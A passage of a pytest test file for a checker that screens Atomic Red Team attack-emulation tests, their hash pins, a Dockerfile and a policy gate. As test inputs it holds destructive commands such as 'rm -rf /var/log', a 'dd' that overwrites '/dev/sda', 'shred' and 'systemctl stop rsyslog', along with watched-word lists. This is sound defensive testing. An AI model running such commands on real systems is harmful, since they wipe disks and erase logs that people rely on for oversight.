    # The one allowlisted test holds none, and a key's folder or a word inside another is no word.
    [listed] = [t for t in tests if t["auto_generated_guid"] == PINNED_GUID]
    assert emulate_screen.watched_words(listed) == []
    for plain in ("cat ~/.ssh/authorized_keys", "cat /proc/sync", "echo shipping > /tmp/x", "uname -a"):
        assert emulate_screen.watched_words({"executor": {"command": plain}}) == [], plain


def test_a_watched_word_in_an_inputs_default_is_read_since_it_is_put_into_the_command(mod, tmp_path):
    change = lambda t: t["input_arguments"]["output_file"].update(default="/var/log/syslog")  # noqa: E731
    assert screen(mod, **pinned_as(tmp_path, pinned_test_changed(change))) == unread("/var/log")


@pytest.mark.parametrize("key", ["command", "cleanup_command"])
@pytest.mark.parametrize("word, line, default", [("dd of=/dev, > /dev/disk", "dd if=/dev/zero of=#{output_file}", "/dev/sda"), ("systemctl stop", "systemctl #{output_file} rsyslog", "stop"),
                                                 ("/var/log", "rm -rf #{output_file}/log/x", "/var")])
def test_a_phrase_split_between_a_command_and_its_inputs_default_is_found(mod, tmp_path, key, word, line, default):
    """The run puts the default into its place in the command, and the check read the two apart. Failed before."""
    def change(t):
        t["executor"][key] += "\n" + line
        t["input_arguments"]["output_file"]["default"] = default

    assert screen(mod, **pinned_as(tmp_path, pinned_test_changed(change))) == unread(word)


@pytest.mark.parametrize("names", [("d", "r"), ("r", "d")], ids=["the outer first", "the inner first"])
def test_a_phrase_in_a_default_that_names_another_input_is_found_in_either_order(mod, tmp_path, names):
    """The defaults were put in once, in the file's order. Failed before with the inner one first."""
    defaults = {"d": "#{r}/log", "r": "/var"}

    def change(t):
        t["executor"]["command"] += "\nrm -rf #{d}"
        t["input_arguments"] = {**t["input_arguments"], **{n: {"description": n, "type": "string", "default": defaults[n]} for n in names}}

    assert screen(mod, **pinned_as(tmp_path, pinned_test_changed(change))) == unread("/var/log")


def test_defaults_that_name_each_other_end_the_search():
    from knight import emulate_screen

    inputs = {f"n{i}": {"default": f"#{{n{(i + 1) % 40}}}#{{n{(i + 1) % 40}}}"} for i in range(40)}
    assert emulate_screen.watched_words({"executor": {"command": "shred #{n0}"}, "input_arguments": inputs}) == ["shred"]


@pytest.mark.parametrize("change, key", [
    (lambda t: t["input_arguments"]["output_file"].update(Default=t["input_arguments"]["output_file"].pop("default")), "Default"),
    (lambda t: t.update(Input_Arguments=t.pop("input_arguments")), "Input_Arguments"),
    (lambda t: t["executor"].update(Elevation_Required=True), "Elevation_Required"),
    (lambda t: t.update(Dependencies=[{"description": "x"}]), "Dependencies")], ids=["Default", "Input_Arguments", "Elevation_Required", "Dependencies"])
def test_a_key_the_image_reads_in_any_case_is_refused_in_another_case(mod, tmp_path, change, key):
    """The check read one spelling and the image every one. Failed before."""
    [error] = screen(mod, **pinned_as(tmp_path, pinned_test_changed(change)))
    assert f"the allowlisted test {PINNED_GUID} holds the key {key!r}, which the image reads in any case" in error


@pytest.mark.parametrize("change", [lambda t: t["executor"].pop("command"), lambda t: t["executor"].update(command="  "),
                                    lambda t: t["executor"].update(Command=t["executor"].pop("command"))], ids=["none", "blank", "Command"])
def test_a_test_with_no_command_text_is_refused_since_its_words_were_not_read(mod, tmp_path, change):
    """The image reads a key in any case and the check read `command` alone. Failed before."""
    [error] = screen(mod, **pinned_as(tmp_path, pinned_test_changed(change)))
    assert f"the allowlisted test {PINNED_GUID} has no command" in error


@pytest.mark.parametrize("line", ["systemctl list-units; echo mask", "cat /etc/services; echo stop", "echo history_of_x", "cat /var/lib/dpkg/status", "history | wc -l", "systemctl status x; echo stop", "echo curly", "dd if=/dev/zero of=/tmp/x", "uname -a > /dev/null", "id 2>/dev/stderr", "lsblk /dev/sda > /tmp/x",
                                  "journalctl -n 5; echo --vacuum"])
def test_a_line_beside_a_watched_word_is_not_one(mod, tmp_path, line):
    assert screen(mod, **pinned_as(tmp_path, pinned_test_changed(lambda t: t["executor"].update(command=line)))) == []


def test_a_reason_for_a_word_or_a_test_that_is_not_there_is_refused(mod, tmp_path):
    inputs = pinned_as(tmp_path, pinned_test_changed(lambda t: None))
    assert screen(mod, **reviewed_table(inputs, {PINNED_GUID: {"curl": "a reason"}})) == [
        f"config/emulate-techniques.yaml: T1082 gives a reason for curl in test {PINNED_GUID}, which does not hold it"]
    assert screen(mod, **reviewed_table(inputs, {GUID: {"curl": "a reason"}})) == [
        f"config/emulate-techniques.yaml: T1082 reviews {GUID}, which containers/invoke-atomic/allowlist.yaml does not list"]
    # A row whose technique the allowlist does not list at all keeps no reason either.
    data = yaml.safe_load(inputs["table"])
    data["techniques"]["T1083"] = {**data["techniques"]["T1082"], "reviewed": {GUID: {"curl": "a reason"}}}
    assert screen(mod, **{**inputs, "table": yaml.safe_dump(data)}) == [
        f"config/emulate-techniques.yaml: T1083 reviews {GUID}, which containers/invoke-atomic/allowlist.yaml does not list"]


@pytest.mark.parametrize("reviewed", [None, {}, [], {PINNED_GUID: {}}, {PINNED_GUID: {"curl": ""}}, {PINNED_GUID: {"curl": 7}},
                                      {PINNED_GUID: {"rm": "a reason"}}, {"cccb070c": {"curl": "a reason"}}, {PINNED_GUID: "curl"}])
def test_a_reviewed_entry_off_its_form_refuses_the_table(mod, tmp_path, reviewed):
    errors = screen(mod, **reviewed_table(pinned_as(tmp_path, pinned_test_changed(lambda t: None)), reviewed))
    assert len(errors) == 1 and errors[0].startswith("config/emulate-techniques.yaml: T1082 must name its tactics and its file"), errors


# --- a second look at the table ---------------------------------------------------------------------------------
# R1: the binding read only lines holding /opt/atomics/ with its slash, so a line writing there under another spelling
# was not seen. Every line naming the Atomic folder in any case is read now: a COPY, ADD or WORKDIR there must be the
# one ADD shape, and a RUN may name /opt/atomics whole, never a path in it. (A RUN that builds the path from parts is
# left to the image's own self-test, which hashes the folder's files at build time.)

@pytest.mark.parametrize("line", [
    "COPY atomics /opt/atomics",
    "WORKDIR /opt/atomics",
    "WORKDIR /opt\nCOPY T1070.yaml atomics/T1082/T1082.yaml",
    "COPY T1070.yaml /opt/Atomics/T1082/T1082.yaml",
    "ADD --checksum=sha256:" + "0" * 64 + " https://example.invalid/x.yaml /OPT/ATOMICS/T1082/T1082.yaml",
    'RUN --network=none ["/bin/mv", "/opt/atomics/T1070", "/opt/atomics/T1082"]',
    'RUN --network=none ["/bin/sh", "-c", "cp /tmp/x /opt/atomics"]' + " && true /opt/atomicsx",
])
def test_every_line_naming_the_atomic_folder_in_any_spelling_is_read(mod, line):
    errors = screen(mod, dockerfile=dockerfile_with(T1082_ADD, T1082_ADD + "\n" + line))
    assert any("containers/invoke-atomic/Dockerfile:" in e and "a line naming the Atomic folder" in e for e in errors), errors


def test_the_shipped_run_line_names_the_atomic_folder_whole_and_passes(mod):
    (run,) = [line for line in DOCKERFILE.read_text(encoding="utf-8").splitlines()
              if line.startswith("RUN") and "atomics" in line]
    assert "/opt/atomics" in run and "/opt/atomics/" not in run
    assert screen(mod) == []


# R2: the copy of the Atomic file was read with the plain loader, where the image reads keys that ignore case.

def test_an_atomic_file_with_a_key_repeated_in_another_case_cannot_be_read(mod, tmp_path):
    text = (FIXTURES / "T1082.yaml").read_text(encoding="utf-8")
    anchor = "    cleanup_command: |\n      rm \"#{output_file}\" 2>/dev/null\n    name: sh\n"
    assert text.count(anchor) == 1
    text = text.replace(anchor, anchor + "  Executor:\n    command: rm -rf /var/log\n    name: sh\n")
    errors = screen(mod, **pinned_as(tmp_path, text))
    assert len(errors) == 1 and errors[0].startswith("tests/fixtures/invoke-atomic/T1082.yaml: cannot be read: ")
    assert "repeats a key its mapping already holds" in errors[0]


def test_an_atomic_file_that_is_not_utf8_cannot_be_read(mod, tmp_path):
    (tmp_path / "T1082.yaml").write_bytes(b"attack_technique: T1082\n\xff\n")
    sha = hashlib.sha256(b"attack_technique: T1082\n\xff\n").hexdigest()
    errors = screen(mod, fixtures=tmp_path, table=table_pinning(sha),
                    dockerfile=dockerfile_with(T1082_ADD, T1082_ADD.replace(T1082_SHA, sha)))
    assert len(errors) == 1 and errors[0].startswith("tests/fixtures/invoke-atomic/T1082.yaml: cannot be read: ")


# --- the image folder's hashes --------------------------------------------------------------------------
# What the binding leaves for the image's next build (a RUN that copies into /opt/atomics named whole, or builds its path
# from parts) is said in check_repo.py, the image's README and selftest header and docs/engineering/known-gaps.md. This holds the next
# build to it: once the image folder changes from what it is here, selftest.ps1 must hash the files under
# /opt/atomics against their pins, or this fails.

IMAGE_FOLDER = REPO / "containers/invoke-atomic"
# The folder's hash when this was last looked at (sha256 over each file's path and bytes, in path order).
IMAGE_FOLDER_AT_ROUND_3 = "63bf19988f9faeba31b79cdfba0ff04f2b610fd5bcd68101140f8ce20aa7a503"


def folder_hash(folder: Path) -> str:
    h = hashlib.sha256()
    for path in sorted(p for p in folder.rglob("*") if p.is_file() and "__pycache__" not in p.parts):
        h.update(path.relative_to(folder).as_posix().encode() + b"\0" + path.read_bytes() + b"\0")
    return h.hexdigest()


def next_build_problem(folder: Path) -> str | None:
    """Why the image folder may not be built as it stands, or None: it changed since that look and its self-test, read
    without its comment lines, does not hash the files under /opt/atomics."""
    if folder_hash(folder) == IMAGE_FOLDER_AT_ROUND_3:
        return None
    code = "\n".join(line for line in (folder / "selftest.ps1").read_text(encoding="utf-8").splitlines()
                     if not line.lstrip().startswith("#"))
    if "/opt/atomics" in code and "Get-FileHash" in code:
        return None
    return ("containers/invoke-atomic/ changed since it was last looked at, and selftest.ps1 does not hash the files under "
            "/opt/atomics against their pins; the next build adds that step (containers/invoke-atomic/README.md)")


def test_the_image_folder_is_built_only_with_the_atomic_files_held_to_their_pins():
    assert next_build_problem(IMAGE_FOLDER) is None


def test_a_changed_image_folder_with_no_hash_step_in_its_selftest_is_refused(tmp_path):
    folder = tmp_path / "containers/invoke-atomic"
    shutil.copytree(IMAGE_FOLDER, folder, ignore=shutil.ignore_patterns("__pycache__"))
    # The folder as it would be with no hash step: the self-test's code lines naming the Atomic folder or a hash are
    # dropped (the real folder holds the step).
    selftest = folder / "selftest.ps1"
    kept = [line for line in selftest.read_text(encoding="utf-8").splitlines(keepends=True)
            if line.lstrip().startswith("#") or not ("/opt/atomics" in line or "Get-FileHash" in line)]
    selftest.write_text("".join(kept), encoding="utf-8")
    with (folder / "run.ps1").open("a", encoding="utf-8") as out:
        out.write("# a later edit\n")
    assert next_build_problem(folder) is not None
    # A hash step in a comment does not count; one in the code does.
    with (folder / "selftest.ps1").open("a", encoding="utf-8") as out:
        out.write("# Get-FileHash /opt/atomics\n")
    assert next_build_problem(folder) is not None
    with (folder / "selftest.ps1").open("a", encoding="utf-8") as out:
        out.write("$Held = Get-ChildItem -Recurse /opt/atomics | Get-FileHash -Algorithm SHA256\n")
    assert next_build_problem(folder) is None


# --- the hash step -------------------------------------------------------------
# selftest.ps1's $AtomicPins, the pins the image's build hashes its Atomic files against, are the table's file_sha256:
# one path per allowlisted technique, <T>/<T>.yaml, and its row's pin.

def test_the_selftests_atomic_pins_are_the_tables():
    text = (IMAGE_FOLDER / "selftest.ps1").read_text(encoding="utf-8")
    block = re.search(r"^\$AtomicPins = \[ordered\]@\{\n(.*?)^\}$", text, re.M | re.S)
    assert block
    pins = dict(re.findall(r"^    '([^'\n]+)' = '([0-9a-f]{64})'$", block.group(1), re.M))
    table = yaml.safe_load((REPO / "config" / "emulate-techniques.yaml").read_text(encoding="utf-8"))
    listed = {row["technique"] for row in yaml.safe_load((IMAGE_FOLDER / "allowlist.yaml").read_text(encoding="utf-8"))["tests"]}
    assert pins == {f"{t}/{t}.yaml": table["techniques"][t]["file_sha256"] for t in listed}


# --- One floor and one reader for the checker and knight plan --emulate --------------------------------

def test_the_checker_reads_the_screen_with_the_plans_floor_and_reader(mod):
    from knight import emulate_screen

    assert mod.EMULATE_DENIED_TACTICS is emulate_screen.DENIED_TACTICS
    assert mod.EMULATE_DENIED_TECHNIQUES is emulate_screen.DENIED_TECHNIQUES
    assert mod._EmulateReader is emulate_screen.Reader and mod._emulate_load is emulate_screen.load


def test_the_screen_reader_refuses_a_merge_key_and_a_key_repeated_in_any_case():
    from knight import emulate_screen

    for text in ("a: 1\nA: 2\n", "a: {b: 1, b: 2}\n", "x: &r {b: 1}\ny:\n  <<: *r\n  c: 2\n"):
        with pytest.raises(yaml.YAMLError):
            emulate_screen.load(text)
    assert emulate_screen.load("a: {b: 1}\n") == {"a": {"b": 1}}


# --- survivors of a mutation run pinned ---------------------------------------------------------------------
# Each refusal of a technique's checks stops that technique's checks, so one fault is named once and a second fault in
# the same technique is not reported on top of it. Deleting a stop changed no test, since each test held one fault.
# These hold two faults each, and expect the first alone.

def test_a_row_whose_id_is_off_its_form_is_named_once_even_when_its_row_is_off_its_form_too(mod):
    data = yaml.safe_load(TABLE.read_text(encoding="utf-8"))
    data["techniques"]["not-an-id"] = "not a row"
    errors = screen(mod, table=yaml.safe_dump(data))
    assert errors == ["config/emulate-techniques.yaml: techniques holds 'not-an-id', which is not a technique id"]


def test_a_pin_that_is_not_the_add_is_named_alone_when_the_copy_is_off_too(mod, tmp_path):
    (tmp_path / "T1082.yaml").write_bytes((FIXTURES / "T1082.yaml").read_bytes() + b"\n")
    errors = screen(mod, table=table_pinning("2" * 64), fixtures=tmp_path)
    assert errors == [f"config/emulate-techniques.yaml: T1082 pins file_sha256 {'2' * 64}, and containers/invoke-atomic/Dockerfile "
                      f"fetches {T1082_SHA}; a new file is a new review of its row"]


def test_a_copy_that_is_not_the_pinned_file_is_named_alone_when_it_is_another_techniques_too(mod, tmp_path):
    text = (FIXTURES / "T1082.yaml").read_text(encoding="utf-8").replace("attack_technique: T1082", "attack_technique: T1070.002", 1)
    (tmp_path / "T1082.yaml").write_text(text, encoding="utf-8")
    errors = screen(mod, fixtures=tmp_path)
    assert errors == [f"tests/fixtures/invoke-atomic/T1082.yaml: is not the file containers/invoke-atomic/Dockerfile pins for "
                      f"T1082 (SHA-256 {T1082_SHA})"]


def test_a_file_of_another_technique_is_named_alone_when_it_lacks_the_allowlisted_test_too(mod, tmp_path):
    text = (FIXTURES / "T1082.yaml").read_text(encoding="utf-8").replace("attack_technique: T1082", "attack_technique: T1070.002", 1)
    text = text.replace("cccb070c-df86-4216-a5bc-9fb60c74e27c", "0" * 8 + "-0000-4000-8000-" + "0" * 12)
    errors = screen(mod, **pinned_as(tmp_path, text))
    assert errors == ["tests/fixtures/invoke-atomic/T1082.yaml: is the Atomic file of T1070.002, not of T1082, so the "
                      "image would run another technique's tests under an allowlisted name"]


def test_a_screen_whose_files_cannot_be_read_is_one_error_and_stops(mod, tmp_path, monkeypatch):
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    errors = screen(mod)
    assert len(errors) == 1 and errors[0].startswith("emulate screen: cannot be read: "), errors


def test_the_screen_reader_names_a_merge_key_in_its_own_words_and_its_annotations_resolve():
    import typing

    from knight import emulate_screen

    with pytest.raises(yaml.YAMLError, match="a merge key is not read in this file"):
        emulate_screen.load("x: &r {b: 1}\ny:\n  <<: *r\n  c: 2\n")
    assert typing.get_type_hints(emulate_screen.Reader.construct_mapping)["return"] == dict[typing.Any, typing.Any]


# The gate holds a copy of the floor, since it reads no file but its policy, catalog and scope. A copy
# that lost an id would let that technique run under a signature. Failed before: gate.rego held no such set.
def test_the_gates_denied_techniques_are_the_screens_floor():
    from knight import emulate_screen, profile

    rego = (REPO / "policy" / "gate.rego").read_text(encoding="utf-8")
    [block] = re.findall(r"^denied_atomic_techniques := \{\n(.*?)^\}$", rego, re.M | re.S)
    held = re.findall(r'"([^"]*)"', block)
    assert sorted(held) == sorted(emulate_screen.DENIED_TECHNIQUES) and len(set(held)) == len(held)
    # The set holds parents, since the rule reads a sub-technique by its parent too, and one sub-technique whose parent is not denied.
    assert [t for t in held if not re.fullmatch(r"T[0-9]{4}", t)] == ["T1547.011"] and "T1547" not in held
    # The gate reads the test input by the shape the profile's input type holds it to.
    [pattern] = re.findall(r"regex\.find_all_string_submatch_n\(`([^`]*)`, input\.inputs\.test, 1\)", rego)
    assert pattern.replace("(T[0-9]{4})", "T[0-9]{4}") == f"^{profile.ATOMIC_REF.pattern}$"
    # The ids the gate refuses in the words for social engineering are the screen's own, each on the denied set.
    [social] = re.findall(r"^social_engineering_techniques := \{(.*?)\}$", rego, re.M | re.S)
    words = re.findall(r'"([^"]*)"', social)
    assert sorted(words) == sorted(emulate_screen.REASONS["social_engineering"]) and set(words) <= set(held)
    # No allowlisted test is one the gate refuses, which would make the image hold a test nothing can run.
    listed = yaml.safe_load(ALLOWLIST.read_text(encoding="utf-8"))["tests"]
    assert not ({t["technique"].split(".")[0] for t in listed} | {t["technique"] for t in listed}) & set(held)


# The ground rules put social engineering out of scope (CONTRIBUTING.md, ground rule 4), and ATT&CK
# files none of these under a denied tactic, so each is denied by id. T1684 is the technique named Social Engineering. Each case
# failed before: a row with an allowed tactic let the test through.
@pytest.mark.parametrize("technique, denied", [("T1566", "T1566"), ("T1566.002", "T1566"), ("T1598", "T1598"), ("T1534", "T1534"),
                                               ("T1684.001", "T1684")])
def test_social_engineering_is_refused_by_id_in_words_of_its_own(mod, technique, denied):
    errors = screen(mod, allowlist=allowlist_of((technique, GUID)), table=table_with(**{technique: ["TA0001"]}))
    assert errors == [f"containers/invoke-atomic/allowlist.yaml: test {GUID} ({technique}) is the denied technique {denied}; the emulate lane runs no social engineering"]


# The test two above runs on no pull request until the debut; the checker does. Each case passed
# before the checker read the gate.
GATE = REPO / "policy" / "gate.rego"


@pytest.mark.parametrize("old, new, differ", [
    ('"T1070", ', "", "T1070"),
    ('"T1665",', '"T1665", "T1082",', "T1082"),
    ('"T1070", "T1485"', '"T1485", "T1071"', "T1070"),
])
def test_a_gate_that_denies_other_techniques_than_the_table_is_refused(mod, old, new, differ):
    text = GATE.read_text(encoding="utf-8")
    assert text.count(old) == 1
    assert screen(mod, gate=text.replace(old, new)) == [
        f"policy/gate.rego: denied_atomic_techniques and config/emulate-techniques.yaml denied_techniques differ on {differ}; "
        "the gate must deny what the reviewed table denies, no less and no more"]


@pytest.mark.parametrize("old, new", [
    ('"T1070", ', '\n\t# "T1070",\n\t'),
    ("denied_atomic_techniques := {", "other_techniques := {"),
    ('"T1665",\n', '"T1665", lower("T1082"),\n'),
], ids=["an id in a comment", "no set", "a built id"])
def test_a_gate_set_the_checker_cannot_read_is_refused(mod, old, new):
    text = GATE.read_text(encoding="utf-8")
    assert text.count(old) == 1
    assert screen(mod, gate=text.replace(old, new)) == [
        "policy/gate.rego: must write denied_atomic_techniques once, as technique ids alone, one set the checker can hold "
        "to config/emulate-techniques.yaml"]
